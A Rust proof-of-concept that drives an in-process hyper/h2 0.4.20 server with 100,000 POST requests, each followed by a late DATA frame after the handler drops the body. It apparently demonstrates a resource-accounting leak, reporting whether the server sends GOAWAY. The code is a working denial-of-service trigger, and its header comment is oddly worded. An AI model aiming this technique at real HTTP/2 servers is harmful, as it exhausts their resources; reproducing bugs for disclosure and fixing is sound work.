//! What becomes of an HTTP/2 connection to a server of h2 0.4.20 when now and then a small piece of a request comes once
//! nobody reads that request any more: the server's own count of small pieces it holds goes up and never down again.
//!
//!   late [BYTES]      how big such a piece is; 9, as the end of what is typed to a command in a virtax machine
use std::convert::Infallible;

use hyper_util::rt::{TokioExecutor, TokioIo};
use tokio::io::{AsyncReadExt, AsyncWriteExt, DuplexStream};

const DATA: u8 = 0;
const HEADERS: u8 = 1;
const SETTINGS: u8 = 4;
const PING: u8 = 6;
const GOAWAY: u8 = 7;
const END_HEADERS: u8 = 4;
const END_STREAM: u8 = 1;
const ACK: u8 = 1;

fn frame(kind: u8, flags: u8, stream: u32, payload: &[u8]) -> Vec<u8> {
    let size = (payload.len() as u32).to_be_bytes();
    let head = [size[1], size[2], size[3], kind, flags];
    [&head[..], &stream.to_be_bytes(), payload].concat()
}

async fn next(from: &mut DuplexStream) -> (u8, u8, u32, Vec<u8>) {
    let mut head = [0; 9];
    from.read_exact(&mut head).await.unwrap();
    let mut payload = vec![0; u32::from_be_bytes([0, head[0], head[1], head[2]]) as usize];
    from.read_exact(&mut payload).await.unwrap();
    (head[3], head[4], u32::from_be_bytes([head[5], head[6], head[7], head[8]]), payload)
}

#[tokio::main(flavor = "current_thread")]
async fn main() {
    let bytes: usize = std::env::args().nth(1).map_or(9, |said| said.parse().unwrap());
    let (mut us, them) = tokio::io::duplex(1 << 20);
    let (unread, mut unreads) = tokio::sync::mpsc::unbounded_channel();
    let (answer, answers) = tokio::sync::mpsc::unbounded_channel::<()>();
    let answers = std::sync::Arc::new(tokio::sync::Mutex::new(answers));
    tokio::spawn(async move {
        let service = hyper::service::service_fn(move |request: hyper::Request<hyper::body::Incoming>| {
            let (unread, answers) = (unread.clone(), answers.clone());
            async move {
                // The server has what it needs, and reads no more of this request.
                drop(request);
                unread.send(()).unwrap();
                answers.lock().await.recv().await;
                Ok::<_, Infallible>(hyper::Response::new(String::new()))
            }
        });
        let server = hyper::server::conn::http2::Builder::new(TokioExecutor::new());
        let ended = server.serve_connection(TokioIo::new(them), service).await;
        println!("the server's connection ended with {ended:?}");
    });
    us.write_all(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n").await.unwrap();
    us.write_all(&frame(SETTINGS, 0, 0, &[])).await.unwrap();
    for request in 0..100_000u32 {
        let stream = 2 * request + 1;
        // POST http://x/
        us.write_all(&frame(HEADERS, END_HEADERS, stream, &[0x83, 0x86, 0x84, 0x01, 1, b'x'])).await.unwrap();
        unreads.recv().await;
        us.write_all(&frame(DATA, 0, stream, &vec![0; bytes])).await.unwrap();
        // The piece is there before the answer is.
        tokio::task::yield_now().await;
        let _ = answer.send(());
        loop {
            let (kind, flags, of, payload) = next(&mut us).await;
            match kind {
                SETTINGS | PING if flags & ACK == 0 => {
                    let said = if kind == PING { &payload[..] } else { &[] };
                    us.write_all(&frame(kind, ACK, 0, said)).await.unwrap();
                }
                GOAWAY => {
                    let why = String::from_utf8_lossy(&payload[8..]).into_owned();
                    println!("after {request} requests, each with one piece of {bytes} bytes too late, the server goes away: {why:?}");
                    return tokio::time::sleep(std::time::Duration::from_millis(100)).await;
                }
                HEADERS if of == stream && flags & END_STREAM != 0 => break,
                _ => {}
            }
        }
    }
    println!("100,000 requests, each with one piece of {bytes} bytes too late: the connection is still there");
}
